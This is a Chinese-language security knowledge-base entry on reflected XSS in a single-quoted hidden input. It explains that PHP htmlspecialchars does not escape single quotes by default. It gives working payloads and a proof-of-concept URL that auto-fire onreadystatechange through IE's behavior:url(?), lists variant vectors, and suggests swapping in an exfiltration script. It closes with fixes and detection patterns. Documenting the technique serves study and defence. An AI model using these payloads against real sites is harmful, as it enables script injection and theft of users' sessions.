---
id: web-generic-xss-hidden-input-ent-compat-behavior-url-onreadystatechange-ie
title: hidden input 的单引号属性逃逸 + IE behavior:url(?) 触发 onreadystatechange：htmlspecialchars 默认不转义单引号，token='style='behavior:url(?)'onreadystatechange='alert(1) 无交互执行 XSS
type: scenario
domain: web
path: web/generic/xss
technique: hidden-input-ent-compat-single-quote-behavior-onreadystatechange-xss
tags:
- xss
- ie
- hidden-input
- htmlspecialchars
- ent-compat
- behavior
- htc
- onreadystatechange
- attribute-injection
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:00:27+08:00'
  notes: 已对照原文核对：htmlspecialchars 默认不转义单引号、注入点在 hidden 前后两种触发、behavior:url(?) onreadystatechange payload 与 x-ua-compatible IE=10 均与原文一致
url: /docs/web/generic/xss/web-generic-xss-hidden-input-ent-compat-behavior-url-onreadystatechange-ie/
draft: false
kb_aliases:
- hidden input XSS
- input type hidden 属性注入
- htmlspecialchars 单引号
- behavior:url onreadystatechange
- IE hidden onreadystatechange
- ENT_COMPAT 单引号属性逃逸
---

## 一句话结论

`<input type='hidden' name='token' value='<?php echo htmlspecialchars($_GET['token']); ?>'>` 这类页面里，`htmlspecialchars` 默认 flags 是 `ENT_COMPAT`（只转义双引号、不转义单引号），单引号包裹的 value 属性用 `'` 就能闭合并追加属性。但 hidden input 不渲染、不能点击/聚焦，大部分事件无法自然触发；在 IE 下可用 `behavior:url(?)`（HTC）引发 `onreadystatechange` 自动触发：payload `'style='behavior:url(?)'onreadystatechange='alert(1)` 无需用户交互即可执行。

## 原理

- **回显点**：`<input type='hidden' name='token' value='<?php echo htmlspecialchars($_GET['token']); ?>'>`，页面有 `<meta http-equiv="x-ua-compatible" content="IE=10">`，响应头 `X-XSS-Protection:0`、`Content-Type:text/html;charset=utf-8`。
- **ENT_COMPAT 的坑**：PHP 5.x/7.x 的 `htmlspecialchars($s)` 默认 `ENT_COMPAT | ENT_HTML401`：双引号转 `&quot;`，**单引号不转**。属性恰好用单引号包裹 → 输入一个 `'` 就闭合 value 属性，后续内容被 HTML 解析器当成新的属性。
- **hidden 的触发困境**：`type=hidden` 的元素不渲染、不能点击、不能聚焦，`onclick`、`onfocus`、`onmouseover` 等事件不会自然发生。原文分两种：
  1. 注入点在 `type="hidden"` 属性**之前**（且不能闭合掉 input）：可以覆盖 `type` 为其他可交互类型，如 `<input value="a" src=1 onerror=alert(1) type="image" type="hidden">`；
  2. 注入点在之后（本卡）：常见做法是 `' accesskey='x' onclick='alert(/1/)`（需按 Shift+Alt+X）；作者给出无交互方案：`'style='behavior:url(?)'onreadystatechange='alert(1)`。
- **无交互方案**：`behavior:url(?)` 是 IE 的 HTC 行为绑定，会引发元素的状态变化，`onreadystatechange` 事件随之触发；对 hidden input 也有效 → 不需交互即执行 `alert(1)`。
- **原文验证**：`xss14.php?token=%27style=%27behavior:url(?)%27onreadystatechange=%27alert(1)`（IE，原文以 IE=10 文档模式）。

## 触发条件

- 服务端在单引号属性中输出经 `htmlspecialchars`（默认 `ENT_COMPAT`，未传 `ENT_QUOTES`）的输入，输出落在 `<input type='hidden'>` 的 value 属性内。
- 浏览器为 IE，且文档兼容模式支持 `behavior:url` / HTC（页面用 `x-ua-compatible IE=10`）。
- 注入点在 hidden input 的属性内（能闭合单引号追加属性）。
- 页面未开 `X-XSS-Protection: 1` 等拦截（示例显式 `X-XSS-Protection: 0`）。

## 利用步骤

1. 找单引号属性 + `htmlspecialchars` 的 hidden input 回显点；输入单引号看能否闭合（注入 `' onfocus='alert(1)` 若变成属性则成立）。
2. 备选方案：`'accesskey='x' onclick='alert(/1/)`（需快捷键触发）。
3. IE 专用无交互方案：`'style='behavior:url(?)'onreadystatechange='alert(1)`。
4. 打开构造的 URL 看是否弹窗。
5. 换成外带脚本。

## PoC

```html
<!-- 原始 HTML（示意） -->
<input type='hidden' name='token' value='<?php echo htmlspecialchars($_GET['token']); ?>'>
```

```text
http://target.example/xss14.php?token=%27style=%27behavior:url(?)%27onreadystatechange=%27alert(1)
```

解析后：

```html
<input type='hidden' name='token' value=''style='behavior:url(?)'onreadystatechange='alert(1)' >
```

## 变体与关联

- 变体（注入在 hidden 属性前）：`<input value="a" src=1 onerror=alert(1) type="image" type="hidden">`——先把 type 覆盖成可触发错误的 image。
- 变体：`accesskey`+`onclick` 需 Shift+Alt+X 触发（有交互）。
- 相关：`[[web-generic-xss-htmlentities-ent-compat-get-key-attribute-breakout]]`（同 ENT_COMPAT 单引号属性逃逸）、`[[web-generic-xss-bluecms-guestbook-pageid-attribute-breakout]]`（hidden input 单引号/反斜杠语境）、`[[web-generic-xss-auto-trigger-tag-event-vectors]]`。
- 边界：`htmlspecialchars(..., ENT_QUOTES)` 或双引号属性时不成立；非 IE 浏览器不认 `behavior:url`。

## 检测与防御

- 修复：`htmlspecialchars($s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8')`；属性一律双引号。
- 不要因为 hidden input “不可交互”就省略输出编码。
- 检测：请求参数中出现 `behavior:`、`onreadystatechange`；HTML 中出现属性值被单引号闭合后跟 `style=`/`on...=`。
